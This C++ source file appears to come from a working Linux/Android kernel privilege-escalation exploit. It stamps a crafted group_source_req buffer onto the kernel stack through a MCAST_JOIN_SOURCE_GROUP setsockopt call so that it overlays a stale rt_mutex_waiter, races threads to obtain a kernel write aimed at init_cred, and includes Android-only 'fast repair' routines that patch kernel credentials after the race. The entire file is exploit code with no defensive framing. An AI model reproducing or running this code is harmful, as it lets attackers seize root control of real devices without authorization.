#include <netinet/in.h>
#include <ctime>
#include <unistd.h>

#if defined(__clang__)
#pragma clang diagnostic ignored "-Wvla-cxx-extension"
#endif

#include "common.h"
#include "memory/payload_builder.h"
#include "route/route_status.h"
#include "session/exploit_session.hpp"
#include "kernel/target.h"

using namespace lsprivilege;

namespace lsprivilege::route {
    route::RouteStatus do_kernel5_fake_lock_route(const memory::WriteRequest *request) {
        route::RouteStatus status = {.code = ROUTE_RETRYABLE};
        if (!request) {
            status.code = ROUTE_FALLBACK_SAFE;
            status.step = 57;
            status.error_number = EINVAL;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            return status;
        }
        profile::MulticastWaiterLayout layout =
                session::g_exploit_session.profile.multicast_layout();
        /* Absent geometry (e.g. an underivable waiter_off) is a hard refusal:
         * one-shot multicast must never guess a landing. */
        if (!layout.buffer_size || !layout.waiter_offset || !layout.task_offset ||
            !layout.lock_offset) {
            status.step = 58;
            status.error_number = EINVAL;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            pr_warning("multicast geometry incomplete (waiter_off not provided)\n");
            return status;
        }
        const size_t stamp_size = *layout.buffer_size;
        /* VLA size comes from the validated profile geometry; the encode step
         * rejects an undersized buffer before any indexed write. */
    __extension__ unsigned char stamp[stamp_size]; // NOLINT(clang-analyzer-core.VLASize)
        memset(stamp, 0, sizeof(stamp));

        memory::HeapContext &heap = session::g_exploit_session.heap;
        const uintptr_t init_cred_alias =
                session::g_exploit_session.addresses.data_alias(
                        session::g_exploit_session.addresses.init_cred_image_addr());
        uintptr_t node_child = 0;
        if (request->preserve_child) {
            node_child = request->mode == memory::WriteMode::Credential
                                 ? init_cred_alias
                                 : heap.current.fake_right;
            if (!node_child) {
                status.code = ROUTE_FALLBACK_SAFE;
                status.step = 62;
                status.error_number = EINVAL;
                status.userspace_clean = 1;
                status.kernel_disarmed = 1;
                pr_warning("multicast erase node has no child pointer\n");
                return status;
            }
        } else if (request->mode == memory::WriteMode::Credential) {
            node_child = init_cred_alias;
        }

        if (!memory::encode_multicast_erase_node(
                    {reinterpret_cast<std::byte *>(stamp), stamp_size},
                    static_cast<size_t>(*layout.waiter_offset),
                    static_cast<size_t>(*layout.task_offset),
                    static_cast<size_t>(*layout.lock_offset),
                    request->target - 8, node_child,
                    heap.current.fake_task, heap.current.fake_lock)) {
            status.step = 59;
            status.error_number = EOVERFLOW;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            pr_warning("multicast byte injection rejected: waiter=%zu task=%zu "
                       "lock=%zu buffer=%zu\n", static_cast<size_t>(*layout.waiter_offset),
                       static_cast<size_t>(*layout.task_offset),
                       static_cast<size_t>(*layout.lock_offset), stamp_size);
            return status;
        }
        uint16_t family = AF_UNSPEC;
        memcpy(stamp + 8, &family, sizeof(family));

        int32_t fd = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
        if (fd < 0) {
            status.step = 60;
            status.error_number = errno;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            return status;
        }
        session::g_exploit_session.race.consumer_calls.store(0);
        session::g_exploit_session.race.consumer_success.store(0);
        session::g_exploit_session.race.consumer_stop.store(0);
        session::g_exploit_session.race.route_delay_usec.store(0);
        errno = 0;
        /* MCAST_JOIN_SOURCE_GROUP (46), matching the proven 5.15 Honor path;
         * MCAST_BLOCK_SOURCE fails with EADDRNOTAVAIL before the stack copy
         * overwrites the stale rt_mutex_waiter. */
        int32_t stamp_result =
                setsockopt(fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, stamp, (socklen_t) sizeof(stamp));
        status.step = 61;
        status.error_number = errno;
        /* MCAST_JOIN_SOURCE_GROUP validates the zero group address and returns
         * EADDRNOTAVAIL after copying the 264-byte group_source_req to its
         * kernel stack frame; the stack copy is the waiter overlay, so arm the
         * consumer regardless of the setsockopt return value. */
        session::g_exploit_session.race.consumer_go.store(1);
        for (int32_t spin = 0; spin < 100000000 &&
                           session::g_exploit_session.race.consumer_calls.load() == 0; spin++)
            __asm__ volatile (
            "yield"
            ::: "memory");
        session::g_exploit_session.race.consumer_go.store(0);
        while (session::g_exploit_session.race.consumer_inflight.load())
            __asm__ volatile (
            "yield"
            ::: "memory");
        close(fd);
        status.userspace_clean = 1;
        status.kernel_disarmed = 1;
        if (stamp_result == 0 ||
            session::g_exploit_session.race.consumer_success.load() > 0) {
            status.step = 0;
            status.error_number = 0;
            status.code = ROUTE_OK;
        } else {
            status.code = ROUTE_FALLBACK_SAFE;
        }
        pr_info("multicast route status=%d clean=%d/%d step=%d errno=%d\n",
                status.code, status.userspace_clean, status.kernel_disarmed,
                status.step, status.error_number);
        return status;
    }

    /* Acquire every userspace resource owned by the TCP route. No PI consumer or
 * punch operation is armed until this function has completed successfully. */
} // namespace lsprivilege::route

#if defined(__ANDROID__)
#include "race/threads.hpp"
#include "route/route_policy.hpp"

namespace lsprivilege::route {
    /* MulticastPolicy route hooks (Batch 4). Declared in route_policy.hpp,
     * defined here because the implementations are Android-only. The one-shot
     * route keeps its own small stack frame in
     * do_kernel5_fake_lock_route() and shares only the pure payload encoding. */
    bool MulticastPolicy::w2_fast_repair_prebuild(
        session::ExploitSession &exploit_session) noexcept {
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) + 8,
            memory::WriteMode::Zero, 1);
        (exploit_session.heap.current.base) =
                support::prepare_good_kernel_page(repair_request);
        if (!(exploit_session.heap.current.base) || !support::stash_prebuilt_page()) {
            pr_warning("W2 fast repair prebuild failed\n");
            support::discard_prebuilt_page();
            return false;
        }
        pr_info("W2 fast repair payload prebuilt\n");
        return true;
    }

    bool MulticastPolicy::w2_fast_repair_activate(
        session::ExploitSession &exploit_session) noexcept {
        if (!support::activate_prebuilt_page()) {
            pr_warning("W2 fast repair activation failed\n");
            return false;
        }
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) + 8,
            memory::WriteMode::Zero, 1);
        pr_info("W2b: firing prebuilt init_cred+8 repair\n");
        exploit_session.race.fast_repair.store(1);
        const Status repaired = race::run_main_route_threads(repair_request);
        exploit_session.race.fast_repair.store(0);
        if (!repaired) {
            pr_warning("W2 fast repair route failed\n");
            return false;
        }
        return true;
    }
} // namespace lsprivilege::route
#endif
